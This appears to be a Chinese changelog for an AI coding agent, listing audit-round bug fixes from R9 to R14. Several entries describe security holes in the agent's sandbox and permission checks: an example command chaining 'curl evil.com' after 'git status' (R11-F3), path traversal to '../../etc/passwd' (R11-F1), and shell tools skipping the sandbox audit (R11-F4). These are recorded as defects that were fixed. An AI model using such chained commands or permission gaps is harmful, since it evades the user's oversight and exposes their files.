**修复**：分配失败时记录 warn 日志，让用户知道沙箱限制未生效。

**文件**：`crates/cncoder-sandbox/src/os_sandbox.rs`

#### R14-F6: MessageContent Deref 文档增强

**问题**：`types.rs` 的 `Deref for MessageContent` 对 Blocks 变体返回空字符串，隐式 Deref 调用可能得到空内容。

**修复**：添加文档注释明确警告，调用方应使用 `as_text()` 获取完整文本。

**文件**：`crates/cncoder-models/src/types.rs`

#### R14-F7: CLI unreachable! 改为安全返回

**问题**：`main.rs:4827` 的 `unreachable!("SubagentWorker 应在欢迎横幅前处理")` 在命令分发中存在 panic 风险，未来重构改变处理顺序会崩溃。

**修复**：改为 `tracing::error!` + `return Ok(())`。

**文件**：`crates/cncoder-cli/src/main.rs`

#### R14-F8: headless 未知 provider 增加 warn 日志

**问题**：`headless.rs` 的 `create_headless_router` 中未知 provider 类型静默回退到 OpenAI，无任何日志提示。

**修复**：回退时记录 warn 日志。

**文件**：`crates/cncoder-cli/src/headless.rs`

#### R14-F9: provider None 时保存用户消息

**问题**：`chat.rs` 的 provider 为 None 时仅发送 Error 事件，用户消息未被持久化，导致用户输入丢失。

**修复**：在 else 分支中也调用 `save_chat_history` 保存用户消息。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R14-F10: archive create unreachable! 改为 Err

**问题**：`executor.rs:6939` 的 `unreachable!()` 与同文件 extract 模式（已改为返回 Err）不一致，未来新增格式时会 panic。

**修复**：改为 `Err(format!("未知的归档格式: ..."))`，与 extract 模式保持一致。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R14-F11: Settings 空 catch 增加 console.error

**问题**：`Settings.tsx:1061` 的 `invoke("set_config", ...).catch(() => {})` 在组件卸载时静默丢弃 API Key 持久化错误。

**修复**：增加 `console.error` 记录失败原因。

**文件**：`gui/src/components/Settings.tsx`

#### R14-F12: permission create_dir_all 失败增加日志

**问题**：`permission.rs` 的 `save_persistent_rules` 和 `save_to_file` 中 `create_dir_all` 失败被静默忽略。

**修复**：失败时记录 warn 日志。

**文件**：`crates/cncoder-sandbox/src/permission.rs`

#### R14 附加修复: TUI 版本号硬编码

**问题**：`tui.rs:992` 标题栏版本号硬编码为 `v0.1.0-alpha`，未使用 `env!("CARGO_PKG_VERSION")`，与实际版本不一致。

**修复**：改为 `format!(" v{}", env!("CARGO_PKG_VERSION"))`。

**文件**：`crates/cncoder-cli/src/tui.rs`

## [0.1.92] - 2026-07-23

### 第十三轮全面审计与修复（R13）

通过六维度并行审计（数据完整性、数值与边界、字符串与编码、状态机一致性、配置与初始化、日志与可观测性），发现并修复 20 项缺陷，覆盖 SQLite 并发写 busy_timeout、usize 加法溢出、JSON 拼接格式破坏、崩溃恢复状态归一化、取消时丢弃不完整 tool_calls、工具参数日志脱敏、glob 点号转义、UTF-8 BOM 剥离、字节安全截断、rewind 瞬态计数器重置、热重载 permission_mode 同步、PluginRuntime reload 一致性、FTS5 索引重建、费用聚合字符串兼容、数据库行映射解析失败告警等。

#### R13-F1: SQLite busy_timeout 防并发写失败

**问题**：`session_store_sqlite.rs` 与 `persistent_memory.rs` 未设置 `busy_timeout`，并发写时立即返回 `SQLITE_BUSY` 错误。

**修复**：在 `synchronous` pragma 后添加 `busy_timeout=5000`，让写操作等待 5 秒而非立即失败。

**文件**：`crates/cncoder-core/src/session_store_sqlite.rs`、`crates/cncoder-core/src/persistent_memory.rs`

#### R13-F2: usize 加法溢出 panic

**问题**：`executor.rs` 中 `start + l as usize` 在极端情况下（大偏移量）可能溢出，debug 构建 panic、release 构建回绕。

**修复**：改用 `saturating_add` 防止溢出。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R13-F3: 搜索范围结束索引溢出

**问题**：`executor.rs` 中 `start + 5` 同样存在溢出风险。

**修复**：改用 `saturating_add(5).min(lines.len())`。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R13-F4: JSON 拼接格式破坏

**问题**：`chat.rs` 使用 `format!("{{\"error\": \"{}\"}}", e)` 拼接 JSON，当错误消息含引号或反斜杠时破坏 JSON 格式。

**修复**：改用 `serde_json::json!({"error": e.to_string()}).to_string()` 宏构造。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R13-F5: 崩溃恢复状态归一化

**问题**：`agent.rs` 的 `restore_loop_state` 直接恢复保存的非终态状态（Inferring/Executing/Compacting），导致状态机错乱。

**修复**：将非终态状态强制归一化为 Idle，并记录 warn 日志。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R13-F6: 取消时丢弃不完整 tool_calls

**问题**：用户取消推理时，半收集状态的 tool_calls（arguments JSON 不完整、id/name 缺失）仍会被执行，导致混乱错误。

**修复**：取消时检测并丢弃所有 tool_calls，保留已生成 content 作为响应。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R13-F7: 工具参数日志脱敏

**问题**：`agent.rs` 与 `executor.rs` 的 debug 日志记录 `tc.function.arguments`，可能包含密码、私钥、文件内容等敏感信息。

**修复**：改为记录 `tc.function.name`，移除参数内容。

**文件**：`crates/cncoder-core/src/agent.rs`、`crates/cncoder-tools/src/executor.rs`

#### R13-F8: glob_to_regex 点号转义

**问题**：`queries.rs` 的 `glob_to_regex` 未转义 `.`，导致 `test.spec.ts` 中的 `.` 匹配任意字符。

**修复**：在正则元字符转义列表中补齐 `.`。

**文件**：`crates/cncoder-codegraph/src/graph/queries.rs`

#### R13-F9: UTF-8 BOM 剥离

**问题**：`sync_engine.rs` 与 `index.rs` 使用 `fs::read_to_string` 读取文件，未处理 Windows 上 VS/Notepad 保存的 BOM 文件，导致首个字符为 `\u{feff}` 影响解析。

**修复**：新增 `read_to_string_no_bom()` 工具函数，`strip_prefix('\u{feff}')` 剥离 BOM。

**文件**：`crates/cncoder-codegraph/src/sync/sync_engine.rs`、`crates/cncoder-codegraph/src/context/index.rs`

#### R13-F10: 字节安全截断

**问题**：`index.rs` 与 `formatter.rs` 使用 `chars().take()` 按字符截取，但 CJK 字符占 3 字节，实际字节数可能达 `max_len * 3`，超出预期。

**修复**：改为字节安全截断，使用 `is_char_boundary` 回退到字符边界。

**文件**：`crates/cncoder-codegraph/src/context/index.rs`、`crates/cncoder-codegraph/src/context/formatter.rs`

#### R13-F11: 推理结束后更新会话状态

**问题**：`chat.rs` 的 `save_chat_history` 未在推理结束后更新会话状态，导致会话状态卡在 Inferring。

**修复**：推理结束后将状态设为 `WaitingForUser`。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R13-F12: rewind_checkpoint 重置瞬态计数器

**问题**：`agent.rs` 的 `rewind_checkpoint` 未重置 `recent_tool_signatures`、`failed_approaches`、`loop_detection_count`、`consecutive_tool_failures`、`consecutive_compactions`、`circuit_breaker` 等瞬态计数器，导致回退后立即触发循环检测或断路器。

**修复**：rewind 时清空所有瞬态计数器并重置断路器。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R13-F13: Error 状态重置 consecutive_compactions

**问题**：`agent.rs` 进入 Error 状态时未重置 `consecutive_compactions`，导致恢复后首次压缩即触发强制截断。

**修复**：Error 状态转换时重置压缩计数器。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R13-F14: cancel_token 清理一致性

**问题**：`lib.rs` 的 `load_session` 与 `new_session` 未清理 `cancel_token`，导致切换会话后 `stop_inference` 读到陈旧 token。

**修复**：在 load_session 和 new_session 中清理 cancel_token。

**文件**：`gui/src-tauri/src/lib.rs`

#### R13-F15: .len()→.chars().count() 用于显示

**问题**：多处使用 `.len()`（字节数）作为"字符数"显示给用户，CJK 文本显示偏大。

**修复**：改为 `.chars().count()` 用于显示消息。

**文件**：`crates/cncoder-core/src/agent.rs`、`crates/cncoder-core/src/context.rs`、`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-cli/src/headless.rs`

#### R13-F16: 热重载 permission_mode 同步 + plugin_runtime 重建

**问题**：`main.rs` 配置热重载时未同步 executor 的 `permission_mode`，也未重建 `plugin_runtime`，导致配置变更不生效。

**修复**：热重载时同步 permission_mode 并重建 plugin_runtime。

**文件**：`crates/cncoder-server/src/main.rs`

#### R13-F17: PluginRuntime::reload 一致性

**问题**：`runtime.rs` 的 `reload()` 未像 `new()` 一样加载 `settings.json` 中的 hooks，导致热重载后 hooks 丢失。

**修复**：reload 中添加 settings.json hooks 加载逻辑。

**文件**：`crates/cncoder-plugins/src/runtime.rs`

#### R13-F18: FTS5 索引重建方法

**问题**：`persistent_memory.rs` 缺少 FTS5 索引重建接口，索引损坏时无法恢复。

**修复**：新增 `rebuild_fts_index()` 方法，执行 `INSERT INTO memories_fts(memories_fts) VALUES('rebuild')`。

**文件**：`crates/cncoder-core/src/persistent_memory.rs`

#### R13-F19: aggregate_costs 兼容字符串数值

**问题**：`session_store.rs` 的 `aggregate_costs` 假设 `total_cost_usd` 始终为数值类型，但旧版本数据可能存储为字符串，导致解析失败返回 0。

**修复**：先尝试 `as_f64()`，失败再尝试 `as_str().parse::<f64>()`。

**文件**：`crates/cncoder-core/src/session_store.rs`

#### R13-F20: 数据库行映射解析失败告警

**问题**：`models.rs` 的 `row_to_*` 函数在枚举解析失败时静默回退到默认值，无任何日志，难以排查数据问题。

**修复**：新增 `warn_parse_fail()` 辅助函数，解析失败时记录 warn 日志。

**文件**：`crates/cncoder-codegraph/src/db/models.rs`

## [0.1.91] - 2026-07-23

### 第十二轮全面审计与修复（R12）

通过六维度并行审计（资源管理、输入验证、跨平台、错误恢复、性能与并发、API 契约与前端），发现并修复 18 项缺陷，覆盖路径遍历与 strip_prefix 错误处理、resolve_path 授权分支、secrets_scan 文件大小限制、os_sandbox kill_on_drop+timeout、slash 命令与 run_skill_script 子进程安全、文件原子写入、CLI 编辑器异步化、CREATE_NO_WINDOW 全局补齐、notebook_edit CRLF 处理、codegraph spawn_blocking 包装、plugin_runtime 读锁释放、Mutex 毒药恢复、HTTP 错误响应体脱敏、流式降级错误保留、工具参数解析失败脱敏、Promise.allSettled 替代 Promise.all 等。

#### R12-F1: codegraph 路径校验

**问题**：`codegraph_tools.rs` 多个工具直接拼接用户输入的 `file_path` 到工作目录，未校验是否在项目根目录内，存在路径遍历风险。

**修复**：新增 `validate_path_in_root` 校验函数，对所有接受 `file_path` 的工具进行 `canonicalize` + `starts_with` 校验。

**文件**：`crates/cncoder-tools/src/codegraph_tools.rs`

#### R12-F2: resolve_path 授权分支

**问题**：`executor.rs` 的 `resolve_path` 在授权检查失败时直接返回错误，但未区分「路径不存在」与「无权限」两种情况，导致新建文件场景被误拒。

**修复**：对父目录存在但目标不存在的路径放行授权检查。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R12-F3: session root_path 校验

**问题**：`session.rs` 的 `load_session` 直接拼接 `root_path` 未校验，可被构造恶意路径访问项目外文件。

**修复**：新增 `validate_root_path` 校验绝对路径在允许范围内。

**文件**：`crates/cncoder-server/src/handlers/session.rs`

#### R12-F4: strip_prefix 错误处理

**问题**：`codegraph_tools.rs` 使用 `strip_prefix` 后 `unwrap()`，当路径前缀不匹配时 panic。

**修复**：改为 `?` 传播错误并返回友好提示。

**文件**：`crates/cncoder-tools/src/codegraph_tools.rs`

#### R12-F5: secrets_scan 文件大小限制

**问题**：`secrets_scan.rs` 读取文件无大小上限，扫描超大文件可能导致 OOM。

**修复**：新增 10MB 文件大小限制，超限跳过并记录警告。

**文件**：`crates/cncoder-core/src/secrets_scan.rs`

#### R12-F6: os_sandbox kill_on_drop + timeout

**问题**：`os_sandbox.rs` 子进程未设置 `kill_on_drop`，Future 被 drop 时子进程继续运行成为孤儿进程；且无超时保护。

**修复**：添加 `kill_on_drop(true)` 和 30s 超时包裹。

**文件**：`crates/cncoder-sandbox/src/os_sandbox.rs`

#### R12-F7: slash 命令与 run_skill_script 子进程安全

**问题**：`runtime.rs` 的 slash 命令执行和 `run_skill_script` 未设置 `kill_on_drop` 和 `CREATE_NO_WINDOW`。

**修复**：补齐 `kill_on_drop(true)` 和 `creation_flags(0x08000000)`。

**文件**：`crates/cncoder-plugins/src/runtime.rs`

#### R12-F8: 文件原子写入

**问题**：`files.rs` 的 `write_file` 直接写入目标文件，崩溃时产生半截文件。

**修复**：改为 `tmp + rename` 原子写入模式。

**文件**：`crates/cncoder-server/src/handlers/files.rs`

#### R12-F9: CLI 编辑器异步化

**问题**：`main.rs` 使用 `std::process::Command` 调用编辑器，阻塞 tokio runtime。

**修复**：改为 `tokio::process::Command` 并设置超时。

**文件**：`crates/cncoder-cli/src/main.rs`

#### R12-F10: CREATE_NO_WINDOW 全局补齐

**问题**：多处子进程调用（has_ripgrep 探测、/diff、/changes、rewind_git_snapshot、gh 命令、run_hook_command）未设置 `CREATE_NO_WINDOW`，Windows 上会闪现控制台窗口。

**修复**：统一补齐 `creation_flags(0x08000000)`。

**文件**：`crates/cncoder-tools/src/executor.rs`、`crates/cncoder-cli/src/main.rs`、`crates/cncoder-core/src/checkpoint.rs`、`crates/cncoder-tools/src/uri_resolver.rs`、`crates/cncoder-plugins/src/hooks.rs`

#### R12-F11: notebook_edit CRLF 处理

**问题**：`executor.rs` 的 `notebook_edit` 使用 `split('\n')` 切分行，在 Windows CRLF 行尾下残留 `\r` 导致内容错乱。

**修复**：改为 `str::lines()` 正确处理 CRLF。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R12-F12: codegraph spawn_blocking 包装

**问题**：`codegraph_tools.rs` 在 async 函数中直接调用同步 SQLite IO，阻塞 tokio runtime。

**修复**：用 `tokio::task::spawn_blocking` 包装同步文件操作。

**文件**：`crates/cncoder-tools/src/codegraph_tools.rs`

#### R12-F13: 释放 plugin_runtime 读锁后再 execute_hooks

**问题**：`chat.rs` 中 `plugin_runtime.read().await` 读锁在 `execute_hooks().await` 期间持有，hook 执行可能耗时 30s，阻塞热重载等写操作。

**修复**：在锁内 clone 出 `hook_manager` 的 Arc，释放读锁后再执行 hooks，内联 `should_proceed` 逻辑。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R12-F14: Mutex 毒药恢复

**问题**：`persistent_memory.rs` 和 `session_store_sqlite.rs` 的 `conn.lock().map_err(...)` 在 Mutex poisoned 时返回错误，后续所有操作永久失败。

**修复**：全部替换为 `unwrap_or_else(|e| e.into_inner())` 强制恢复（共 13 处）。

**文件**：`crates/cncoder-core/src/persistent_memory.rs`、`crates/cncoder-core/src/session_store_sqlite.rs`

#### R12-F15: HTTP 错误响应体脱敏

**问题**：`provider.rs` 文心 access_token 请求 URL query 携带 `client_secret`，错误响应体可能回显敏感信息；文心一言 API 错误响应体无大小限制，超大响应导致 OOM。

**修复**：access_token 错误消息只含 status code，响应体仅 debug 日志；API 错误响应体限制 2048 字符。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R12-F16: 工具参数解析失败不回传 raw_arguments

**问题**：`chat.rs` JSON 解析失败时 `raw_arguments` 回传原始参数字符串给模型，可能泄露敏感信息或注入文本。

**修复**：改为返回结构化错误（`tool_name` + 错误提示），不回传原始参数。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R12-F17: 流式降级保留原始错误

**问题**：`agent.rs` 流式推理失败回退非流式时，原始流式错误信息丢失，导致难以区分「认证失败」与「不支持流式」。

**修复**：在回退错误消息中拼接原始流式错误（2 处：`try_stream_inference` 和 `try_route_stream_inference`）。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R12-F18: Promise.all → allSettled

**问题**：`ChatPanel.tsx` 和 `GitPanel.tsx` 使用 `Promise.all`，单点失败导致模型列表/git 状态全部无法加载。

**修复**：改为 `Promise.allSettled`，部分成功时仍加载可用数据，仅全部失败时显示错误。

**文件**：`gui/src/components/ChatPanel.tsx`、`gui/src/components/GitPanel.tsx`

### 验证

- `cargo check`：通过（0 错误 0 警告）
- `cargo clippy --all-targets -- -D warnings`：通过
- `cargo test`：392 passed, 0 failed, 1 ignored
- `npm run build`：通过

## [0.1.90] - 2026-07-23

### 第十一轮全面审计与修复（R11）

通过六维度并行审计（资源管理、输入验证、跨平台、错误恢复、性能与并发、API 契约与前端），发现并修复 15 项缺陷，覆盖 task_id 路径遍历、save_hooks 丢失字段、persistent_rule 绕过元字符检查、bash/shell 沙箱漏检、checkpoint rewind 文件删除不对称、AppState panic 注释矛盾、undo/redo 同步 IO 阻塞、FileTreeNode 全树重渲染、repo map N+1 查询、find_skill_dir 跟随 symlink、session_store.load 静默吞没错误、SessionInfo 死代码、FileTree 监听器泄漏、项目上下文缓存无上限等问题。

#### R11-F1: task_id 路径遍历

**问题**：`persistent_memory.rs` 的 `markdown_path_for` 直接拼接 `task_id` 到路径，Agent/LLM 可传入 `../../etc/passwd` 导致任意文件覆盖。

**修复**：新增 `validate_single_component` 校验，拒绝含分隔符/`..`/空字节的 task_id。

**文件**：`crates/cncoder-core/src/persistent_memory.rs`

#### R11-F2: save_hooks 持久化丢失字段

**问题**：`save_hooks` 手动构造 JSON 仅保留 4 个字段，丢失 name/hook_type/prompt/agent_config/enabled/timeout/async_run 共 7 个字段，重启后 Hook 配置退化为默认值。

**修复**：改用 `serde_json::to_value(h)` 完整序列化。

**文件**：`gui/src-tauri/src/lib.rs`

#### R11-F3: persistent_rule 绕过 shell 元字符检查

**问题**：`permission.rs` 的 `check_command` 中 persistent_rule 检查在元字符检查之前，`git status; curl evil.com` 会因 `starts_with("git")` 命中持久化规则而绕过元字符检查。

**修复**：将 shell 元字符检查移到 persistent_rule 之前。

**文件**：`crates/cncoder-sandbox/src/permission.rs`

#### R11-F4: bash/shell 沙箱漏检

**问题**：`chat.rs` 沙箱检查仅匹配 `run_command` 工具名，遗漏 `bash`/`shell`，导致这两类工具绕过审计层。

**修复**：扩展匹配 `run_command | bash | shell`，并支持 `command`/`script`/`cmd` 多字段名。

**文件**：`crates/cncoder-server/src/handlers/chat.rs`

#### R11-F5: checkpoint rewind git 路径未删除新增文件

**问题**：`checkpoint.rs` 的 rewind git 快照回退路径仅处理 `content.is_some()` 的文件，跳过了 `content.is_none()` 的文件（检查点后新建的文件），导致工作区状态不一致。

**修复**：补齐 `None` 分支的删除逻辑，与非 git 路径对称。

**文件**：`crates/cncoder-core/src/checkpoint.rs`

#### R11-F6: AppState panic 与注释矛盾

**问题**：注释承诺"失败时继续启动"，但代码用 `panic!` 崩溃，文档与行为不一致。

**修复**：修正注释明确说明 panic 是故意的开发期诊断手段。

**文件**：`gui/src-tauri/src/lib.rs`

#### R11-F7: HookEntry 接口字段缺失

**问题**：`Settings.tsx` 的 `HookEntry` 接口缺少 `timeout`/`async_run`/`agent_config` 字段，前端无法编辑这些配置。

**修复**：补全接口字段，收紧 `hook_type` 为联合类型，同步更新新建 Hook 对象。

**文件**：`gui/src/components/Settings.tsx`

#### R11-F8: undo/redo 同步 IO 阻塞 runtime

**问题**：`executor.rs` 的 `capture_undo_action`/`execute_undo_action`/`execute_redo_action` 使用 `std::fs` 同步 IO，阻塞 tokio runtime。

**修复**：全部替换为 `tokio::fs` 异步 IO，`read_file_for_undo` 改为 async。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R11-F9: FileTreeNode 全树重渲染

**问题**：`FileTreeNode` 的 `memo` 无自定义比较函数，`expandedDirs`/`dirChildren` 引用变化导致整棵树重渲染。

**修复**：添加自定义 `arePropsEqual`，仅当当前节点相关状态变化时才重渲染。

**文件**：`gui/src/components/FileTree.tsx`

#### R11-F10: repo map N+1 查询阻塞

**问题**：`generate_and_inject_repo_map` 对每个文件执行独立数据库查询，大型项目每次发消息触发 1000+ 次查询。

**修复**：限制最多处理 500 个文件，防止极端情况阻塞过久（完整修复需批量查询接口+缓存，记录为已知优化项）。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R11-F11: find_skill_dir 跟随 symlink

**问题**：`marketplace.rs` 的 `find_skill_dir` 使用 `path.is_dir()` 跟随 symlink，恶意插件可用 symlink 逃逸到敏感目录。

**修复**：新增 `is_real_dir` 函数，使用 `symlink_metadata` 检测并跳过 symlink。

**文件**：`crates/cncoder-plugins/src/marketplace.rs`

#### R11-F12: session_store.load 静默吞没错误

**问题**：3 处 `session_store.load().await.ok()` 静默丢弃存储错误，会话元数据丢失且无日志。

**修复**：改为 `match`，错误时记录 `tracing::warn!` 日志。

**文件**：`gui/src-tauri/src/lib.rs`

#### R11-F13: SessionInfo 死代码

**问题**：`SessionInfo` 结构体未被使用且缺少 `camelCase` rename，若未来启用会导致 API 契约不一致。

**修复**：删除死代码。

**文件**：`gui/src-tauri/src/lib.rs`

#### R11-F14: FileTree 事件监听器泄漏

**问题**：`FileTree.tsx` 的 `setup().catch()` 未处理组件在 `listen()` resolve 前已卸载的竞态，导致监听器泄漏。

**修复**：补齐 `.then()` 处理，卸载后立即注销监听器。

**文件**：`gui/src/components/FileTree.tsx`

#### R11-F15: 项目上下文缓存无上限

**问题**：`context.rs` 的 `detect_project_context` 使用无上限的 `HashMap` 缓存，长期运行切换大量项目目录导致内存增长。

**修复**：限制缓存条目数为 32，超限时淘汰旧条目。

**文件**：`crates/cncoder-core/src/context.rs`

## [0.1.89] - 2026-07-23

### 第十轮全面审计与修复（R10）

通过六维度并行审计（功能完成度、业务逻辑、并发安全、错误处理、API 契约、GUI 前端），发现并修复 17 项缺陷，覆盖检查点索引非原子写入、索引损坏无降级重建、检查点内容损坏阻断加载、记忆文件损坏静默丢弃、代码图谱边统计丢失、Token 缓存 LRU 淘汰失效、流式推理超时硬编码、退避抖动范围错误、gh CLI 子进程无超时、git worktree 子进程 stdin 未关闭、持久记忆更新错误分类、GUI 异步 setState 无卸载守卫、列表 key 不稳定、alert 阻塞 UI 等问题。另修复 3 处 config_test 过时断言（default_provider/default_model 在 R2.3e 已改为空字符串）。

#### R10-F1: checkpoint save_index 非原子写入

**问题**：R9-F5 只修复了 `save_checkpoint`，遗漏了 `save_index`。`save_index` 仍使用 `tokio::fs::write`，崩溃导致 index.json 半截文件。

**修复**：`save_index` 改用 `atomic_write_json`（tmp + rename）。

**文件**：`crates/cncoder-core/src/checkpoint.rs`

#### R10-F2: 检查点索引损坏无降级重建

**问题**：`load_index` 遇到解析错误时直接返回 Err，导致整个检查点系统不可用。实际上磁盘上的 `{id}.json` 文件仍可用，可重建索引。

**修复**：解析失败时备份原文件（`.corrupt-{timestamp}`），扫描磁盘所有 `{id}.json` 提取 meta 重建索引，按 created_at 排序。

**文件**：`crates/cncoder-core/src/checkpoint.rs`

#### R10-F3: 检查点内容损坏阻断加载

**问题**：`load_checkpoint` 遇到解析错误时直接返回 Err，损坏的检查点文件残留导致每次加载都失败。

**修复**：解析失败时从索引移除该条目并删除损坏文件，返回带清理说明的错误。

**文件**：`crates/cncoder-core/src/checkpoint.rs`

#### R10-F4: MemoryPanel 异步 setState 无卸载守卫

**问题**：`handleSearch`/`handleAdd`/`executeDelete` 三个 async 函数在 await 后直接 setState，组件卸载后触发 React 警告（Can't perform state update on unmounted component）。

**修复**：添加 `isMountedRef` 检查，await 后 setState 前验证组件仍挂载。

**文件**：`gui/src/components/MemoryPanel.tsx`

#### R10-F5: ChatPanel 粘贴图片列表 key 不稳定

**问题**：粘贴图片列表使用 `key={index}`，动态增删图片时 React DOM 复用错误，可能导致图片预览错乱。

**修复**：`PastedImage` 类型新增 `id` 字段，粘贴时用 `crypto.randomUUID()` 生成，`key` 改用 `img.id`。

**文件**：`gui/src/components/ChatPanel.tsx`

#### R10-F6: 记忆文件损坏静默丢弃

**问题**：`dreaming.rs` 的 `load_memories` 遇到解析错误时 `unwrap_or_else(|_| Vec::new())` 静默丢弃，用户无法察觉数据损坏，也无法恢复。

**修复**：解析失败时备份原文件（`.corrupt-{timestamp}`），日志记录备份路径。

**文件**：`crates/cncoder-core/src/dreaming.rs`

#### R10-F7: 代码图谱边统计丢失

**问题**：`index_project` 方法中 `let _ = resolver.resolve_all()?;` 丢弃了 resolver 创建的边数统计，`edges_created` 数据不准确。`sync` 方法错误地尝试累加到不存在的 `SyncResult.edges_created` 字段。

**修复**：`index_project` 累加 `resolver_stats.edges_created`；`sync` 方法改为 `tracing::debug!` 日志记录（SyncResult 无 edges_created 字段）。

**文件**：`crates/cncoder-codegraph/src/sync/sync_engine.rs`

#### R10-F8: GUI 多组件异步 setState 无卸载守卫

**问题**：GitPanel（5 处）、usePlugins（1 处）、AgentViewPanel（1 处）的 async 函数在 await 后直接 setState，组件卸载后触发 React 警告。

**修复**：所有相关 async 函数添加 `isMountedRef` 检查。

**文件**：`gui/src/components/GitPanel.tsx`、`gui/src/hooks/usePlugins.ts`、`gui/src/components/AgentViewPanel.tsx`

#### R10-F9: 列表 key 使用数组索引不稳定

**问题**：SearchPanel 搜索结果使用 `key={i}`，FileTree 右键菜单使用 `key={i}`，动态增删时 React DOM 复用错误。

**修复**：SearchPanel 改用 `` `${result.path}-${result.line ?? ""}` ``；FileTree 改用 `key={item.label}`。

**文件**：`gui/src/components/SearchPanel.tsx`、`gui/src/components/FileTree.tsx`

#### R10-F11: 持久记忆更新错误分类

**问题**：`persistent_memory.rs` 的 `update` 方法用 `.ok()` 吞掉所有查询错误，将真实数据库错误（非"条目不存在"）也当作 None 处理，导致后续 INSERT 失败而无法定位根因。

**修复**：区分 `QueryReturnedNoRows`（返回 None）与其他错误（返回 Err）。

**文件**：`crates/cncoder-core/src/persistent_memory.rs`

#### R10-F12: gh CLI 子进程无超时

**问题**：`read_gh_resource` 调用 `gh CLI` 无超时，网络异常或 gh 未认证时子进程可能挂起，阻塞工具执行。stdin 未关闭可能导致 gh 等待输入。

**修复**：添加 30s 超时（`tokio::time::timeout`）和 `stdin(Stdio::null())`，超时返回明确错误提示。

**文件**：`crates/cncoder-tools/src/uri_resolver.rs`

#### R10-F13: git worktree 子进程 stdin 未关闭

**问题**：`worktree.rs` 的 `create`/`cleanup` 调用 git 命令未关闭 stdin，git 可能等待输入导致挂起。

**修复**：两处 git 命令添加 `.stdin(std::process::Stdio::null())`。

**文件**：`crates/cncoder-tools/src/worktree.rs`

#### R10-F14: FileTree 使用 alert 阻塞 UI

**问题**：FileTree 右键菜单错误处理使用 `alert()`，阻塞主线程且不符合 Tauri 应用规范。

**修复**：改为 `toast("error", ...)` 非阻塞通知。

**文件**：`gui/src/components/FileTree.tsx`

#### R10-F15: Token 缓存 LRU 淘汰失效

**问题**：`token_counter.rs` 的缓存使用裸 `HashMap`，淘汰时 `keys().next()` 是随机移除而非 LRU（最近最少使用），可能淘汰高频使用的条目。

**修复**：新增 `TokenCache` 结构（HashMap + VecDeque 维护插入顺序），`insert` 时淘汰队首最旧条目。

**文件**：`crates/cncoder-core/src/token_counter.rs`

#### R10-F16: 流式推理超时硬编码

**问题**：`provider.rs` 两处 `tokio::time::timeout` 硬编码 `300` 秒，错误消息也硬编码"5分钟"，修改时需同步多处。

**修复**：提取 `STREAM_TIMEOUT_SECS` 常量，错误消息用 `format!("流式推理超时（{}秒）", STREAM_TIMEOUT_SECS)`。

**文件**：`crates/cncoder-models/src/provider.rs`

#### R10-F17: 退避抖动范围错误

**问题**：`agent.rs` 的 jitter 计算 `75 + (jitter_seed % 50)` 生成 75-124，但注释和意图是 75%-125%，遗漏了 125。

**修复**：改为 `75 + (jitter_seed % 51)` 生成 75-125。

**文件**：`crates/cncoder-core/src/agent.rs`

#### R10-T1: config_test 过时断言

**问题**：`config_test.rs` 中 3 处断言期望 `default_provider = "custom"`、`default_model = "custom-model-name"`，但 R2.3e 已将这两个默认值改为空字符串，测试断言未同步更新导致失败。

**修复**：更新断言为空字符串，添加注释说明 R2.3e 设计决策。

**文件**：`crates/cncoder-core/tests/integration/config_test.rs`

## [0.1.88] - 2026-07-23

### 第九轮全面审计与修复（R9）

通过五维度并行审计（功能完成度、业务逻辑、数据一致性、API 契约、测试覆盖），发现并修复 13 项缺陷，覆盖推理超时默认值不一致、multi_edit 非原子写入、disabled_plugins 非原子写入、send_message 清空元数据、checkpoint 非原子写入、Hook serde rename 导致 save_hooks 失败、split_command_chain 零测试、git 工具 non-git 目录误报、resume_session 元数据不同步、write_locks 内存泄漏、DiagnosticInfo 缺 filePath、Config 解析失败无备份等问题。

#### R9-F1: inference_timeout_secs 默认值不一致

**问题**：config.rs init 模板写入 `inference_timeout_secs = 300`，但 agent.rs 代码默认值为 `120`，测试断言为 `120`，三者不一致导致用户首次 init 后推理超时静默翻倍。

**修复**：统一模板默认值为 `120`。

**文件**：`crates/cncoder-core/src/config.rs`

#### R9-F2: execute_multi_edit 非原子写入

**问题**：`execute_multi_edit` 最终落盘使用 `tokio::fs::write` 而非原子写入，崩溃时产生半截文件。与 `execute_write_file`/`write_edit_file` 使用 `atomic_write_file` 不一致。

**修复**：改用 `crate::atomic_write_file`。

**文件**：`crates/cncoder-tools/src/executor.rs`

#### R9-F3: save_disabled_plugins 非原子写入

**问题**：`save_disabled_plugins` 直接 `tokio::fs::write`，崩溃导致禁用列表损坏，配合 `load_disabled_plugins` 静默返回空 Vec，已禁用的危险插件可能复活。

**修复**：改用 `cncoder_tools::atomic_write_file`（tmp + rename）。

**文件**：`crates/cncoder-plugins/src/compat.rs`

#### R9-F4: send_message 增量保存清空元数据

**问题**：`send_message` 在推理开始前增量保存时，用默认值覆盖已存在会话的 title/config/snapshots/parent_session_id/model 等字段，导致用户自定义标题被覆盖、checkpoint 链断裂、分支血缘丢失。

**修复**：先 `session_store.load` 获取已有数据，仅更新 messages/updated_at/status，保留其余字段。

**文件**：`gui/src-tauri/src/lib.rs`

#### R9-F5: checkpoint 非原子写入

**问题**：`save_checkpoint`/`save_index` 使用 `tokio::fs::write`，崩溃导致检查点或索引文件损坏，回滚点丢失。

**修复**：添加 `atomic_write_json` 辅助函数（tmp + rename），在两处使用。

**文件**：`crates/cncoder-core/src/checkpoint.rs`

#### R9-F7: Hook 结构体 hook_type serde rename 导致 save_hooks 失败

